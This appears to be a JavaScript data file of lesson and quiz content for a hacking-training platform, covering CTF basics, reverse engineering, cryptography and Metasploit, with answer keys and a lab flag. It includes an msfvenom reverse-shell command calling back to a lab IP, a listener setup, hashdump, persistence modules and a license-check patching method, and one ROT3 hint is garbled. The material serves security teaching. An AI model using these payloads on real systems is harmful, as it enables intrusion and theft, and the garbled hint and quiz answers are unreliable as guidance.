/* ════════════════════════════════════════════════════
   ROOM 7: BEGINNER CTF (6 tasks)
════════════════════════════════════════════════════ */
"ctf-beginner::0":{
  title:"What is CTF?",
  reading:`<h2>Gamified Hacking Practice</h2>
    <p>A <strong>Capture The Flag (CTF)</strong> competition presents hacking challenges across categories — Web, Cryptography, Forensics, Reverse Engineering, Binary Exploitation (Pwn), and OSINT — each hiding a secret string called a <strong>flag</strong>, conventionally formatted as <code>flag{some_text_here}</code>.</p>
    <p>CTFs are how most professional hackers actually learned and continue to sharpen their skills — they turn abstract security concepts into hands-on puzzles with an unambiguous "did I succeed" answer: did you find the flag?</p>`,
  caseStudy:[
    {emoji:"🚩",who:"Why CTFs Work",role:"Learning by Doing",desc:"Reading about SQL injection is one thing. Actually bypassing a login form and seeing 'flag{...}' appear on screen builds real, sticky understanding that theory alone never does."}
  ],
  questionText:"What does CTF stand for?",
  choices:["Cyber Threat Framework","Capture The Flag","Code That Flows","Common Test Format"],
  answer:"capture the flag",
  hint:"Competitive hacking competitions where you find hidden flags for points."
},
"ctf-beginner::1":{
  title:"Base64 Encoding",
  reading:`<h2>The Most Common Encoding You'll See</h2>
    <p><strong>Base64</strong> represents binary data using only printable text characters (A-Z, a-z, 0-9, +, /), padded with <code>=</code> at the end if needed. It's everywhere — email attachments, API tokens, image data embedded in HTML — and crucially, <strong>it is not encryption</strong>. Anyone can decode it instantly, with no key required.</p>
    <p>You can usually spot Base64 by its character set and the trailing <code>=</code> padding.</p>`,
  codeBlocks:[{label:"Decoding Base64",code:`echo 'aGVsbG8=' | base64 -d
# hello`}],
  questionText:"What does 'aGVsbG8=' decode to in Base64?",
  choices:["world","hello","admin","flag"],
  answer:"hello",
  hint:"Run: echo 'aGVsbG8=' | base64 -d in your terminal."
},
"ctf-beginner::2":{
  title:"Caesar Cipher",
  reading:`<h2>The Oldest Trick in Cryptography</h2>
    <p>A <strong>Caesar cipher</strong> shifts every letter by a fixed number of positions in the alphabet. ROT13 (shift by 13) is the most common variant seen in CTFs, partly because applying it twice returns the original text. For a ROT3 cipher, you shift each letter back 3 positions to decode: A↔X, B↔Y, C↔Z, and so on.</p>`,
  codeBlocks:[{label:"Manually decoding ROT3",code:`# 'khoor' shifted back 3:
# k → h    h → e    o → l    o → l    r → o
# Result: hello`}],
  questionText:"What does 'khoor' decode to using ROT3 (shift back 3)?",
  choices:["world","hello","flag","admin"],
  answer:"hello",
  hint:"k→h, h→e, h→l, r→o, u→r. Shift each letter 3 positions back."
},
"ctf-beginner::3":{
  title:"Hex Encoding",
  reading:`<h2>Reading Hexadecimal</h2>
    <p>Hexadecimal represents bytes using digits 0-9 and letters A-F, where each pair of hex characters represents one byte. File signatures ("magic bytes") are almost always discussed in hex — you'll see this constantly when examining unknown files in forensics challenges.</p>`,
  codeBlocks:[{label:"Converting hex to text",code:`echo '48656c6c6f' | xxd -r -p
# Hello`}],
  questionText:"What tool converts hex to readable text in Linux?",
  choices:["hexdump","xxd","od","base64"],
  answer:"xxd",
  hint:"xxd -r -p converts hex back to plain text. xxd creates hex dumps."
},
"ctf-beginner::4":{
  title:"Steganography",
  reading:`<h2>Hiding in Plain Sight</h2>
    <p><strong>Steganography</strong> conceals data inside other, innocent-looking files — an image, an audio clip, even a video — without obviously altering how the file looks or sounds. Common CTF tools: <code>steghide</code> (extracts hidden data with a passphrase), <code>strings</code> (pulls readable text out of any binary file), <code>binwalk</code> (finds files embedded inside other files), and <code>exiftool</code> (reads hidden metadata).</p>`,
  codeBlocks:[{label:"First check on any unknown file",code:`strings suspicious_image.png | head -20
# always check for hidden text before anything fancier`}],
  questionText:"What command extracts readable strings from binary files?",
  choices:["grep","strings","cat","find"],
  answer:"strings",
  hint:"strings finds printable character sequences in any file."
},
"ctf-beginner::5":{
  title:"Find All the Flags",
  reading:`<h2>Put It All Together on a Real Machine</h2>
    <p>Time to hunt for flags on an actual deployed machine instead of just reading about it. SSH in as the <code>player</code> user and explore — and remember from the Linux Fundamentals room that hidden files start with a dot and won't show up with a plain <code>ls</code>.</p>`,
  codeBlocks:[{label:"Hunting for flags",code:`ssh player@TARGET_IP -p 22
# password: password123

ls -la ~
# look carefully — is there a file starting with a dot?

cat ~/.hidden_flag.txt`}],
  boxes:[{type:"tip",icon:"🔍",text:"This is exactly the lesson from earlier: always run <code>ls -la</code>, never just <code>ls</code>. Plenty of real CTF flags (and real-world leaked credentials) hide in dotfiles people forget to check."}],
  questionText:"What is the flag hidden in the player's home directory?",
  choices:null,
  answer:"flag{h4ckl4b_r00t3d_1t}",
  hint:"SSH in (password123), then: ls -la ~ and cat any flag files you find, including hidden dotfiles."
},

/* ════════════════════════════════════════════════════
   ROOM 8: REVERSE ENGINEERING (10 tasks)
════════════════════════════════════════════════════ */
"reverse-engineering::0":{
  title:"What is Reverse Engineering?",
  reading:`<h2>Understanding Software Without Its Source Code</h2>
    <p><strong>Reverse engineering (RE)</strong> is the process of analyzing a compiled program to understand what it does, without access to its original source code. It's used to find security vulnerabilities, crack software license checks, and analyze malware to understand exactly what it's doing to a victim machine.</p>
    <p>The very first command worth running on any unknown file is simply <code>file</code> — it identifies the file type, architecture, and whether it's statically or dynamically linked, in one line.</p>`,
  codeBlocks:[{label:"Always start here",code:`file /bin/ls
# /bin/ls: ELF 64-bit LSB executable, x86-64, dynamically linked`}],
  questionText:"What command identifies the type of a file?",
  choices:["type","file","stat","format"],
  answer:"file",
  hint:"file /bin/ls tells you the architecture, format and linking type."
},
"reverse-engineering::1":{
  title:"Strings Analysis",
  reading:`<h2>Free Information, No Disassembly Required</h2>
    <p><code>strings</code> extracts all printable text sequences embedded in a binary — and it's astonishing how often this alone reveals something useful: hardcoded passwords, debug messages left in by accident, internal URLs, or flag strings in a CTF binary. Always run this before reaching for a disassembler.</p>`,
  codeBlocks:[{label:"Quick wins with strings",code:`strings ./binary | grep -i 'pass\\|flag\\|key'`}],
  questionText:"What command extracts readable strings from a compiled binary?",
  choices:["grep","strings","cat","less"],
  answer:"strings",
  hint:"strings binary | grep keyword finds specific strings quickly."
},
"reverse-engineering::2":{
  title:"File Analysis with xxd",
  reading:`<h2>Reading the Raw Bytes</h2>
    <p><code>xxd</code> shows a file's raw bytes in hexadecimal alongside their ASCII representation. Every file format begins with a unique "magic number" — the first few bytes that identify what type of file it is, regardless of its extension. ELF Linux executables always start with <code>7f 45 4c 46</code> — readable as <code>.ELF</code>.</p>`,
  codeBlocks:[{label:"Viewing magic bytes",code:`xxd /bin/ls | head -3
# 00000000: 7f45 4c46 0201 0100 ...`}],
  questionText:"What are the first 4 bytes of an ELF Linux executable in hex?",
  choices:["4d5a9000","7f454c46","89504e47","504b0304"],
  answer:"7f454c46",
  hint:"7f ELF — that's the magic number. Also readable as .ELF"
},
"reverse-engineering::3":{
  title:"objdump — Disassembly",
  reading:`<h2>Turning Machine Code Back Into Assembly</h2>
    <p><code>objdump</code> disassembles compiled ELF binaries back into x86 assembly instructions. By default it uses AT&T syntax; adding <code>-M intel</code> switches to Intel syntax, which most learners find easier to read. Look for recognizable patterns: function entry points, conditional jumps, and comparisons — these are where the program's logic actually lives.</p>`,
  codeBlocks:[{label:"Disassembling with Intel syntax",code:`objdump -M intel -d /bin/ls | head -50`}],
  questionText:"What tool disassembles Linux ELF binaries?",
  choices:["readelf","objdump","nm","strip"],
  answer:"objdump",
  hint:"objdump -d shows the assembly. -M intel uses Intel syntax."
},
"reverse-engineering::4":{
  title:"GDB — GNU Debugger",
  reading:`<h2>Watching a Program Run, Instruction by Instruction</h2>
    <p>Static analysis (reading disassembly) only gets you so far. <strong>GDB</strong> lets you actually <em>run</em> the program under controlled conditions, pausing at any point to examine exactly what's happening. <code>break main</code> sets a breakpoint at the program's entry function, and from there you can step through line by line.</p>`,
  codeBlocks:[{label:"Basic GDB workflow",code:`gdb ./binary
break main
run
next       # step over
step       # step into
info registers`}],
  questionText:"What GDB command sets a breakpoint at a function?",
  choices:["stop","break","pause","halt"],
  answer:"break",
  hint:"break main sets a breakpoint at the main function. Or break *0xaddress."
},
"reverse-engineering::5":{
  title:"x86 Assembly Basics",
  reading:`<h2>The Handful of Instructions You'll See Constantly</h2>
    <ul>
      <li><code>mov</code> — move data between registers/memory</li>
      <li><code>push</code> / <code>pop</code> — stack operations</li>
      <li><code>call</code> / <code>ret</code> — call a function, return from it</li>
      <li><code>cmp</code> — compare two values, setting CPU flags</li>
      <li><code>je</code> / <code>jne</code> — jump if (not) equal, based on those flags</li>
      <li><code>jmp</code> — unconditional jump, no flag check</li>
    </ul>
    <p>A typical if-statement in compiled code looks almost exactly like: <code>cmp</code> followed by a conditional jump such as <code>je</code> or <code>jne</code>.</p>`,
  questionText:"What assembly instruction compares two values?",
  choices:["mov","cmp","add","jmp"],
  answer:"cmp",
  hint:"CMP sets CPU flags based on comparison. Followed by je/jne to branch."
},
"reverse-engineering::6":{
  title:"Ghidra — NSA Reverse Engineering Tool",
  reading:`<h2>Free, Powerful, and Surprisingly Origin'd</h2>
    <p><strong>Ghidra</strong> decompiles binaries into readable, C-like pseudo-code — vastly easier to follow than raw assembly. It was developed internally by the <strong>NSA</strong> and publicly released as free, open-source software in 2019, instantly becoming one of the most widely used RE tools in the world.</p>
    <p>Typical workflow: File → Import the binary → let it auto-analyze → browse functions in the decompiler window.</p>`,
  questionText:"Who created and released Ghidra for free?",
  choices:["Google","NSA","Microsoft","MIT"],
  answer:"nsa",
  hint:"National Security Agency released it in 2019. It's now open source."
},
"reverse-engineering::7":{
  title:"ltrace & strace",
  reading:`<h2>Watching What a Program Talks To</h2>
    <p>Rather than reading code, you can simply watch a program's behavior at runtime. <code>strace</code> traces every <strong>system call</strong> a program makes — file opens, network connections, process spawns. <code>ltrace</code> traces <strong>library function calls</strong> instead. Both reveal a program's actual behavior with zero source code or disassembly needed.</p>`,
  codeBlocks:[{label:"Watching system calls live",code:`strace ./binary
# shows every open(), read(), write(), connect() call made`}],
  questionText:"What tool traces system calls made by a program?",
  choices:["ltrace","strace","gdb","objdump"],
  answer:"strace",
  hint:"strace ./program shows every kernel call the program makes."
},
"reverse-engineering::8":{
  title:"Patching Binaries",
  reading:`<h2>Editing Compiled Code Directly</h2>
    <p>Sometimes the goal isn't just to understand a binary, but to <em>change its behavior</em> — classically, bypassing a software license check. If you find a comparison-then-jump (<code>cmp</code> + <code>je</code>) that decides "license valid → continue, else → exit," changing that conditional jump's opcode to an unconditional <code>jmp</code> forces it down the "valid" path regardless of the actual comparison.</p>`,
  codeBlocks:[{label:"The opcode swap",code:`# je  (jump if equal)   = opcode 0x74
# jmp (always jump)      = opcode 0xEB
# changing one byte changes the program's entire logic flow`}],
  questionText:"What assembly instruction performs an unconditional jump?",
  choices:["je","jne","jmp","call"],
  answer:"jmp",
  hint:"JMP always jumps. JE only jumps if equal. Changing JE to JMP bypasses checks."
},
"reverse-engineering::9":{
  title:"Anti-Debugging Techniques",
  reading:`<h2>When Software Fights Back Against Analysis</h2>
    <p>Malware authors don't want to be reverse engineered. A common defense uses the <code>ptrace</code> system call: a process calls <code>ptrace(PTRACE_TRACEME)</code> on itself — if a debugger is already attached, this call fails, since only one tracer is allowed at a time. The program detects the failure and can refuse to run, exit, or behave deceptively.</p>`,
  questionText:"What system call do programs use to detect debuggers?",
  choices:["fork","ptrace","exec","mmap"],
  answer:"ptrace",
  hint:"ptrace(PTRACE_TRACEME) fails if already being traced by a debugger."
},

/* ════════════════════════════════════════════════════
   ROOM 9: CRYPTOGRAPHY FUNDAMENTALS (10 tasks)
════════════════════════════════════════════════════ */
"cryptography::0":{
  title:"Encryption vs Encoding vs Hashing",
  reading:`<h2>Three Words People Constantly Confuse</h2>
    <ul>
      <li><strong>Encryption</strong> — reversible, but only with the correct key (AES, RSA).</li>
      <li><strong>Encoding</strong> — reversible by anyone, no key needed (Base64, hex). Provides zero security.</li>
      <li><strong>Hashing</strong> — one-way; cannot be reversed at all (MD5, SHA256). Used to verify, not to hide-and-recover.</li>
    </ul>
    <p>A surprising number of real (and CTF) vulnerabilities come from developers mistaking Base64 encoding for actual encryption — it provides zero confidentiality, since anyone can decode it instantly.</p>`,
  questionText:"What is converting plaintext to ciphertext with a key called?",
  choices:["Hashing","Encoding","Encryption","Compression"],
  answer:"encryption",
  hint:"Encryption requires a key to reverse. Encoding does not."
},
"cryptography::1":{
  title:"Caesar Cipher & ROT13",
  reading:`<h2>The Simplest Cipher in History</h2>
    <p>A <strong>Caesar cipher</strong> shifts each letter by a fixed amount. <strong>ROT13</strong> (shift by exactly 13) is special because the alphabet has 26 letters — applying ROT13 twice returns you to the original text, which is why it's the most commonly seen variant in puzzles and CTFs.</p>`,
  codeBlocks:[{label:"Decoding ROT13 in one line",code:`echo 'uryyb' | tr 'A-Za-z' 'N-ZA-Mn-za-m'
# hello`}],
  questionText:"What does 'uryyb' decode to using ROT13?",
  choices:["world","hello","admin","flag"],
  answer:"hello",
  hint:"Run: echo 'uryyb' | tr 'A-Za-z' 'N-ZA-Mn-za-m'"
},
"cryptography::2":{
  title:"Hashing — MD5 & SHA",
  reading:`<h2>One-Way Fingerprints</h2>
    <p>A <strong>hash function</strong> takes input of any size and produces a fixed-size "fingerprint." The same input always produces the same output, but you cannot reverse a hash back into its original input. <strong>MD5</strong> produces 128 bits, <strong>SHA1</strong> produces 160, and <strong>SHA256</strong> — the modern standard — produces 256 bits (64 hex characters).</p>
    <p>Hashes are used for password storage, verifying file integrity, and digital signatures.</p>`,
  codeBlocks:[{label:"Comparing hash outputs",code:`echo -n 'password' | md5sum
echo -n 'password' | sha256sum`}],
  questionText:"How many bits does SHA256 produce?",
  choices:["128","160","256","512"],
  answer:"256",
  hint:"SHA256 produces a 256-bit (64 hex character) hash."
},
"cryptography::3":{
  title:"Hash Cracking with Hashcat",
  reading:`<h2>Recovering Plaintext from a Hash</h2>
    <p>Since hashes can't be mathematically reversed, cracking them means <em>guessing</em> — hashing huge numbers of candidate passwords and comparing the result to the target hash. <strong>Hashcat</strong> is the world's fastest cracker, using GPU acceleration to test billions of guesses per second against wordlists like <strong>rockyou.txt</strong> (14 million real leaked passwords).</p>`,
  codeBlocks:[{label:"Cracking an MD5 hash",code:`hashcat -m 0 hash.txt rockyou.txt
# -m 0 specifies the hash type (MD5)`}],
  questionText:"What popular tool cracks password hashes using wordlists?",
  choices:["John the Ripper","Hashcat","Hydra","Aircrack"],
  answer:"hashcat",
  hint:"Hashcat is the world's fastest password cracker. GPU-accelerated."
},
"cryptography::4":{
  title:"Salting — Defeating Rainbow Tables",
  reading:`<h2>Why Two Identical Passwords Shouldn't Hash the Same</h2>
    <p>A <strong>rainbow table</strong> is a precomputed database mapping common password hashes back to their plaintext — incredibly fast to use, but only works against unsalted hashes. <strong>Salting</strong> adds random, unique data to each password before hashing, so even identical passwords produce completely different hashes — making rainbow tables useless. Modern password schemes (bcrypt, scrypt, argon2) build salting in by default.</p>`,
  questionText:"What technique adds random data before hashing to defeat rainbow tables?",
  choices:["Padding","Salting","Stretching","Encoding"],
  answer:"salting",
  hint:"A salt is random data added to the password before hashing."
},
"cryptography::5":{
  title:"Symmetric Encryption — AES",
  reading:`<h2>Same Key, Both Directions</h2>
    <p><strong>AES (Advanced Encryption Standard)</strong> uses the exact same key to both encrypt and decrypt — fast and efficient, but both parties must somehow already share that key securely. AES supports 128, 192, or 256-bit keys, and modes matter: <strong>ECB</strong> is famously insecure (identical plaintext blocks produce identical ciphertext, leaking patterns), while <strong>GCM</strong> provides both encryption and built-in authentication.</p>`,
  questionText:"What is the most widely used symmetric encryption algorithm?",
  choices:["RSA","AES","SHA256","Diffie-Hellman"],
  answer:"aes",
  hint:"Advanced Encryption Standard. Same key for encrypt and decrypt."
},
"cryptography::6":{
  title:"Asymmetric Encryption — RSA",
  reading:`<h2>Two Different Keys, Two Different Jobs</h2>
    <p><strong>RSA</strong> uses a key pair: a <strong>public key</strong> anyone can use to encrypt, and a <strong>private key</strong> only the owner holds, used to decrypt. Its security rests on a simple but powerful mathematical fact: multiplying two large prime numbers together is easy, but factoring that product back into its original primes is computationally extremely hard.</p>`,
  questionText:"What mathematical problem is RSA encryption based on?",
  choices:["Sorting","Factoring","Hashing","Graph Coloring"],
  answer:"factoring",
  hint:"Multiplying primes is easy; factoring the result back is extremely hard."
},
"cryptography::7":{
  title:"XOR Cipher",
  reading:`<h2>The Building Block Behind Many Ciphers</h2>
    <p><strong>XOR</strong> (exclusive OR) compares two bits and returns 1 only if they differ. It has one elegant property exploited constantly in cryptography: <code>A XOR A = 0</code> — any value XORed with itself always equals zero. This is also why XORing a ciphertext with the same key used to encrypt it perfectly recovers the original plaintext.</p>
    <p>Its weakness: if the same key repeats across enough data, frequency analysis can break it.</p>`,
  questionText:"What is the result of XOR-ing any value with itself?",
  choices:["1","0","The value itself","Undefined"],
  answer:"0",
  hint:"A XOR A = 0. Always. Any value XORed with itself equals zero."
},
"cryptography::8":{
  title:"JWT Tokens",
  reading:`<h2>Self-Contained Tokens, Often Misconfigured</h2>
    <p>A <strong>JSON Web Token (JWT)</strong> has three Base64-encoded sections separated by dots: <code>header.payload.signature</code>. The signature exists to prove the payload hasn't been tampered with — but common implementation flaws include the "alg:none" attack (simply removing the signature requirement) and weak signing secrets crackable with hashcat.</p>`,
  codeBlocks:[{label:"Decoding a JWT payload",code:`echo 'eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ' | base64 -d`}],
  questionText:"What format are JWT tokens encoded in?",
  choices:["Hex","Base64","ASCII","Binary"],
  answer:"base64",
  hint:"Each section of a JWT is Base64 URL encoded. Decode to read the payload."
},
"cryptography::9":{
  title:"SSL/TLS & HTTPS",
  reading:`<h2>How the Padlock Icon Actually Works</h2>
    <p><strong>TLS</strong> (the modern successor to SSL) encrypts web traffic between browser and server. It cleverly combines both encryption types you've learned: asymmetric crypto (RSA) is used briefly to securely exchange a fast symmetric key (AES), which then encrypts the actual session traffic. A Certificate Authority (CA) signs server certificates to prove the server's identity is genuine.</p>`,
  questionText:"What protocol encrypts web traffic between browser and server?",
  choices:["HTTP","FTP","TLS","DNS"],
  answer:"tls",
  hint:"Transport Layer Security. SSL is the older deprecated version."
},

/* ════════════════════════════════════════════════════
   ROOM 10: METASPLOIT FRAMEWORK (11 tasks)
════════════════════════════════════════════════════ */
"metasploit::0":{
  title:"What is Metasploit?",
  reading:`<h2>The Industry-Standard Exploitation Framework</h2>
    <p><strong>Metasploit Framework</strong> is the world's most widely used penetration testing platform, bundling over 2,000 exploit modules, payloads, and auxiliary tools into one consistent interface. Originally an open-source project, it's now maintained by <strong>Rapid7</strong>, who acquired it in 2009 — the Framework edition remains completely free.</p>`,
  questionText:"What company maintains the Metasploit Framework?",
  choices:["Offensive Security","Rapid7","CrowdStrike","Tenable"],
  answer:"rapid7",
  hint:"Rapid7 acquired Metasploit in 2009. The community version is still free."
},
"metasploit::1":{
  title:"Starting Metasploit",
  reading:`<h2>Your Entry Point</h2>
    <p><code>msfconsole</code> launches Metasploit's primary interactive interface. Adding <code>-q</code> suppresses the (often large) startup banner for a faster, quieter launch. Once inside, the prompt changes to <code>msf6></code>, and <code>db_status</code> confirms whether the framework's database connection is working — needed for some features like host tracking.</p>`,
  codeBlocks:[{label:"Quiet startup",code:`msfconsole -q`}],
  questionText:"What command starts the Metasploit console?",
  choices:["metasploit","msfconsole","msfvenom","msfdb"],
  answer:"msfconsole",
  hint:"Type msfconsole in terminal. Add -q for quiet mode."
},
"metasploit::2":{
  title:"Searching for Exploits",
  reading:`<h2>Finding the Right Module</h2>
    <p>With 2,000+ modules, you need to search effectively. <code>search</code> accepts free text, CVE numbers, or filters: <code>search type:exploit platform:windows</code> narrows results by category and target OS. <code>search cve:2021-44228</code> directly finds the Log4Shell exploit by its CVE identifier.</p>`,
  codeBlocks:[{label:"Filtered search example",code:`search type:exploit platform:linux rank:excellent`}],
  questionText:"What msfconsole command searches for exploit modules?",
  choices:["find","search","lookup","query"],
  answer:"search",
  hint:"search ms17-010 finds EternalBlue. search type:exploit narrows results."
},
"metasploit::3":{
  title:"Using a Module",
  reading:`<h2>Selecting and Preparing an Exploit</h2>
    <p>Once you've found a module, <code>use module/path</code> selects it as your active context. <code>show options</code> then displays every setting the module needs or accepts — required fields are marked clearly. Set them with <code>set OPTION value</code>, then launch with <code>run</code> or <code>exploit</code>.</p>`,
  codeBlocks:[{label:"Selecting a module",code:`use exploit/multi/handler
show options`}],
  questionText:"What msfconsole command selects an exploit module?",
  choices:["select","use","load","run"],
  answer:"use",
  hint:"use exploit/path/name. Then show options to see what needs to be set."
},
"metasploit::4":{
  title:"Setting Options",
  reading:`<h2>The Variables Every Module Needs</h2>
    <ul>
      <li><strong>RHOSTS</strong> — the target's IP (Remote HOSTS)</li>
      <li><strong>RPORT</strong> — the target's port (Remote PORT)</li>
      <li><strong>LHOST</strong> — your own IP, for the target to connect back to (Local HOST)</li>
      <li><strong>LPORT</strong> — your own listening port (Local PORT)</li>
    </ul>
    <p><code>setg</code> instead of <code>set</code> applies a value globally across every module you load afterward — useful when you'll be running several exploits against the same target.</p>`,
  codeBlocks:[{label:"Setting target and listener info",code:`set RHOSTS 10.10.10.1
set LHOST 10.10.10.5
set LPORT 4444`}],
  questionText:"What option sets the target IP in Metasploit?",
  choices:["LHOST","RHOSTS","TARGET","DEST"],
  answer:"rhosts",
  hint:"RHOSTS = Remote Hosts. Use: set RHOSTS TARGET_IP"
},
"metasploit::5":{
  title:"Payloads",
  reading:`<h2>What Actually Runs After Exploitation</h2>
    <p>An exploit gets you in the door; a <strong>payload</strong> is the code that runs once you're inside. <strong>Meterpreter</strong> is Metasploit's signature advanced payload — it operates entirely in memory rather than writing to disk, supports extensive post-exploitation commands, and is far more capable than a basic reverse shell.</p>`,
  questionText:"What is Metasploit's advanced in-memory payload called?",
  choices:["Shellcode","Meterpreter","Beacon","Implant"],
  answer:"meterpreter",
  hint:"Meterpreter runs entirely in memory, leaving no files on disk."
},
"metasploit::6":{
  title:"msfvenom — Payload Generator",
  reading:`<h2>Standalone Payloads Outside the Console</h2>
    <p><strong>msfvenom</strong> generates standalone payload files you can deploy independently of msfconsole — useful for embedding in documents, executables, or web shells. The <code>-f</code> flag controls output format: <code>elf</code> for Linux, <code>exe</code> for Windows, <code>php</code> for web shells, and many more.</p>`,
  codeBlocks:[{label:"Generating a Linux reverse shell",code:`msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f elf > shell.elf`}],
  questionText:"What msfvenom flag specifies the output format?",
  choices:["-o","-f","-t","-x"],
  answer:"-f",
  hint:"-f elf for Linux, -f exe for Windows, -f php for web shells."
},
"metasploit::7":{
  title:"Meterpreter Commands",
  reading:`<h2>Working Inside a Meterpreter Session</h2>
    <p>Once you have a Meterpreter shell, a rich command set becomes available: <code>sysinfo</code> reports the target's OS and architecture, <code>getuid</code> shows your current privilege level, <code>getsystem</code> attempts automatic privilege escalation to SYSTEM, <code>hashdump</code> dumps password hashes, and <code>upload</code>/<code>download</code> transfer files in either direction.</p>`,
  codeBlocks:[{label:"First commands in a new session",code:`meterpreter > sysinfo
meterpreter > getuid
meterpreter > pwd`}],
  questionText:"What meterpreter command shows system information?",
  choices:["sysinfo","getuid","pwd","ps"],
  answer:"sysinfo",
  hint:"sysinfo shows hostname, OS, architecture, and Meterpreter version."
},
"metasploit::8":{
  title:"Post-Exploitation Modules",
  reading:`<h2>Beyond the Initial Shell</h2>
    <p>Metasploit's <code>post/</code> module library covers everything you'd want to do after gaining access: gathering further credentials, escalating privileges, pivoting to other networks. <code>post/multi/recon/local_exploit_suggester</code> automatically scans the compromised host and suggests applicable local privilege escalation exploits, given your current session.</p>`,
  codeBlocks:[{label:"Auto-suggesting privesc options",code:`run post/multi/recon/local_exploit_suggester`}],
  questionText:"What post module suggests local privilege escalation exploits?",
  choices:["local_exploit_suggester","privesc_finder","escalate_check","root_suggester"],
  answer:"local_exploit_suggester",
  hint:"run post/multi/recon/local_exploit_suggester in meterpreter session."
},
"metasploit::9":{
  title:"Multi/Handler — Catching Shells",
  reading:`<h2>The Generic Listener</h2>
    <p>When you deploy a standalone payload (built with msfvenom) somewhere outside of msfconsole, you still need something listening for it to connect back to. <code>exploit/multi/handler</code> is exactly that — a generic catcher for any payload type, as long as the PAYLOAD, LHOST, and LPORT settings match what you actually deployed.</p>`,
  codeBlocks:[{label:"Setting up a catcher",code:`use exploit/multi/handler
set PAYLOAD linux/x86/shell/reverse_tcp
set LHOST 10.10.10.5
set LPORT 4444
run`}],
  questionText:"What Metasploit module catches incoming reverse shell connections?",
  choices:["multi/handler","auxiliary/scanner/listener","exploit/generic/catcher","post/multi/handler"],
  answer:"multi/handler",
  hint:"exploit/multi/handler is the generic listener for all payloads."
},
"metasploit::10":{
  title:"Persistence",
  reading:`<h2>Surviving a Reboot</h2>
    <p>Access gained today might be lost the moment the target machine restarts. <strong>Persistence</strong> techniques ensure continued access — Metasploit offers modules like <code>post/windows/manage/persistence_exe</code> (installs as a Windows service) and <code>post/linux/manage/cron_persistence</code> (adds a scheduled cron job), both designed to re-establish a connection automatically even after the system reboots.</p>`,
  questionText:"What technique allows maintaining access after a system reboots?",
  choices:["Lateral movement","Persistence","Enumeration","Reconnaissance"],
  answer:"persistence",
  hint:"Backdoors, cron jobs, startup scripts — all maintain persistent access."
}

};